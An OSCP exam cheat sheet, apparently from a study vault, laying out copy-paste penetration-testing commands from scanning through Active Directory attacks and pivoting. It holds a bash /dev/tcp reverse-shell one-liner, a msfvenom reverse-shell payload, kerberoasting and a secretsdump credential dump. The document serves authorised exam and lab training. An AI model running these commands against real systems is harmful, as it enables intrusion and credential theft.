---
title: Exam cheat sheet
description: One-screen copy-paste flow for a timed box — scan to report, with jumps
  to full pages.
tags:
  - oscp
  - exam
  - cheatsheet
  - reference
---

# Exam cheat sheet

Set these once per box, then paste downward. Full syntax is one link away in each section.

```bash
export IP=<TARGET_IP>
export LHOST=<YOUR_IP>
export DOMAIN=<DOMAIN>
export USER=<USER>
```

## 1 · Scan

```bash
nmap -p- --min-rate 2000 -oA nmap/all $IP                              # full TCP sweep
nmap -p <PORTS> -sCV -oA nmap/svc $IP                                  # service/version on open ports
sudo nmap -sU --top-ports 50 -oA nmap/udp $IP                          # quick UDP
```

→ [[OSCP/Reference/Network-Enumeration|Network enumeration]] · [[OSCP/02-Enumeration/01-Recon-and-Service-Enumeration|Recon technique]] · [[OSCP/02-Enumeration/Enum-Checklist|Enum checklist]]

## 2 · Enumerate by service

```bash
# Web (80/443/8080...)
whatweb http://$IP; feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
ffuf -w <WL>:FUZZ -u http://$IP -H "Host: FUZZ.$DOMAIN" -fs <SIZE>     # vhost fuzz
# SMB (139/445)
nxc smb $IP -u '' -p '' --shares; smbclient -L //$IP -N
# AD (88/389/636)
nxc smb $IP -u '' -p '' ; rpcclient -U '' -N $IP
```

→ [[OSCP/02-Enumeration/Web-Enumeration|Web enumeration]] · [[OSCP/06-Active-Directory/01-AD-Enumeration|AD enumeration]] · [[OSCP/Reference/Databases|Databases]]

## 3 · Foothold

```bash
# listener
nc -lvnp 4444
# payloads
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o rev.exe
bash -c 'bash -i >& /dev/tcp/'$LHOST'/4444 0>&1'                       # linux revshell
```

→ [[OSCP/Reference/Shells|Shells]] · [[OSCP/Reference/Access-and-Transfers|Access & transfers]] · [[OSCP/03-Initial-Access/README|Web exploitation]] · [[OSCP/Reference/CVE-Reference|CVE reference]]

## 4 · Stabilize & loot creds

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm  # upgrade shell (then Ctrl-Z, stty raw -echo; fg)
```

→ [[OSCP/Reference/Credentials|Credentials (crack/spray)]]

## 5 · Privilege escalation

```bash
# Linux
id; sudo -l; find / -perm -4000 -type f 2>/dev/null; ./linpeas.sh
# Windows
whoami /priv; whoami /all; .\winPEASany.exe
```

→ [[OSCP/04-Linux-Escalation/04-Linux-Privilege-Escalation|Linux privesc]] · [[OSCP/04-Linux-Escalation/Linux-Privesc-Checklist|Linux checklist]] · [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation|Windows privesc]] · [[OSCP/Reference/Windows|Windows ref]]

Local SYSTEM exploits: `OSCP/exploits/` (PrintSpoofer, GodPotato, SharpEfsPotato, EternalBlue).

## 6 · Active Directory

```bash
nxc smb $IP -u $USER -p '<PASS>' --shares
bloodhound-python -u $USER -p '<PASS>' -d $DOMAIN -ns $IP -c all
impacket-GetUserSPNs $DOMAIN/$USER:'<PASS>' -dc-ip $IP -request       # kerberoast
impacket-secretsdump $DOMAIN/$USER:'<PASS>'@$IP                       # dump / DCSync
```

→ [[OSCP/Reference/Active-Directory|AD command bible]] · [[OSCP/Reference/AD-Tools|AD tools picker]] · [[OSCP/06-Active-Directory/03-Kerberos-Certificates-and-Delegation|Kerberos & delegation]] · [[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning|LLMNR poisoning]]

## 7 · Pivot

```bash
# ligolo-ng (attacker): ./proxy -selfcert ; (target): ./agent -connect $LHOST:11601
```

→ [[OSCP/Reference/Pivoting|Pivoting]] · [[OSCP/07-Pivoting/08-Pivoting-and-Lateral-Movement|Pivoting technique]] · [[OSCP/Reference/Sliver|Sliver C2]]

## 8 · Report

Screenshot every flag with `ip a`/`hostname` visible; log each command.

→ [[OSCP/08-Evidence-and-Reporting/Writeup-Templates/Writeup-Template|Writeup template]] · [[OSCP/08-Evidence-and-Reporting/Writeup-Templates/Findings-Template|Findings template]]

---

> [!tip] Stuck? Re-enumerate. Every new credential, user, host, route, or privilege resets the whole chain — go back to step 2 with the new access.
